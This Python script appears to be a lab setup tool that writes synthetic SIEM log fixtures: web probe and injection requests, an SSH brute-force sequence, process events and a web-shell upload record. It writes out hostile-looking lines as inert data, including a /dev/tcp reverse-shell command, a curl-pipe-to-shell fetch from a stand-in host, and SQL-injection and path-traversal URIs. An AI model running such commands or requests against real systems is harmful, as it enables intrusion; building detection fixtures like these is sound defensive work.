#!/usr/bin/env python3
"""Write harmless representative SIEM log fixtures to the mounted lab volumes."""

from __future__ import annotations

import json
import os
from datetime import datetime, timezone
from pathlib import Path


def append_lines(path: Path, lines: list[str]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("a", encoding="utf-8") as stream:
        for line in lines:
            stream.write(line.rstrip("\n") + "\n")


def main() -> None:
    nginx = Path(os.getenv("NGINX_LOG_DIR", "/var/log/lab-nginx"))
    linux = Path(os.getenv("LINUX_LOG_DIR", "/var/log/lab-linux"))
    stamp = datetime.now(timezone.utc).strftime("%d/%b/%Y:%H:%M:%S +0000")
    client = "198.51.100.90"
    user_agent = "siem-lab-replay/1.0"

    # Nginx combined format with inert URI fixtures for recon and web detections.
    web_lines = [
        f'{client} - - [{stamp}] "GET /replay/missing-{index:02d} HTTP/1.1" 404 10 "-" "{user_agent}"'
        for index in range(25)
    ]
    web_lines.extend([
        f'{client} - - [{stamp}] "GET /.env HTTP/1.1" 404 10 "-" "{user_agent}"',
        f'{client} - - [{stamp}] "GET /.git/config HTTP/1.1" 404 10 "-" "{user_agent}"',
        f'{client} - - [{stamp}] "GET /server-status HTTP/1.1" 404 10 "-" "{user_agent}"',
        f'{client} - - [{stamp}] "GET /?id=1%20UNION%20SELECT%20username,password HTTP/1.1" 200 20 "-" "{user_agent}"',
        f'{client} - - [{stamp}] "GET /download?file=..%2f..%2fetc%2fpasswd HTTP/1.1" 400 10 "-" "{user_agent}"',
        f'{client} - - [{stamp}] "GET /tools?name=%3Bid%3B HTTP/1.1" 400 10 "-" "{user_agent}"',
    ])
    append_lines(nginx / "access.log", web_lines)

    auth_lines = [
        f"Dec 01 12:00:0{index} lab-linux-target sshd[4242]: Failed password for root from {client} port 2222 ssh2"
        for index in range(5)
    ]
    auth_lines.append(
        f"Dec 01 12:00:10 lab-linux-target sshd[4242]: Accepted password for root from {client} port 2222 ssh2"
    )
    append_lines(linux / "auth.log", auth_lines)

    def process_record(name: str, command: str, parent: str | None = None) -> str:
        event = {
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "host": {"name": "lab-linux-target", "os": "linux"},
            "source": {"ip": client},
            "user": {"name": "www-data"},
            "process": {
                "name": name,
                "command_line": command,
                "parent_name": parent,
            },
            "event.category": "process",
            "event.outcome": "unknown",
            "raw_log": f"lab replay process event: {name} ({command})",
        }
        return json.dumps(event, separators=(",", ":"))

    append_lines(
        linux / "exec.log",
        [
            process_record("bash", "bash -i /dev/tcp/127.0.0.1/4444"),
            process_record("sh", "sh -c id", "php-fpm"),
            process_record("whoami", "whoami", "php-fpm"),
            process_record("uname", "uname -a", "sshd"),
            process_record("ip", "ip addr", "sshd"),
            process_record("ldapsearch", "ldapsearch -x -H ldap://directory.example.invalid", "sshd"),
            process_record("sh", "curl https://example.invalid/fixture | sh", "sshd"),
        ],
    )

    file_event = {
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "host": {"name": "lab-web-tier", "os": "linux"},
        "source": {"ip": client},
        "file": {
            "path": "/var/www/html/hackable/uploads/lab-shell.php",
            "name": "lab-shell.php",
            "extension": ".php",
        },
        "event.category": "file",
        "event.outcome": "unknown",
        "raw_log": "lab replay upload event (no file is created)",
    }
    append_lines(linux / "files.jsonl", [json.dumps(file_event, separators=(",", ":"))])
    print("Wrote synthetic web, SSH, process, and upload telemetry fixtures.")


if __name__ == "__main__":
    main()
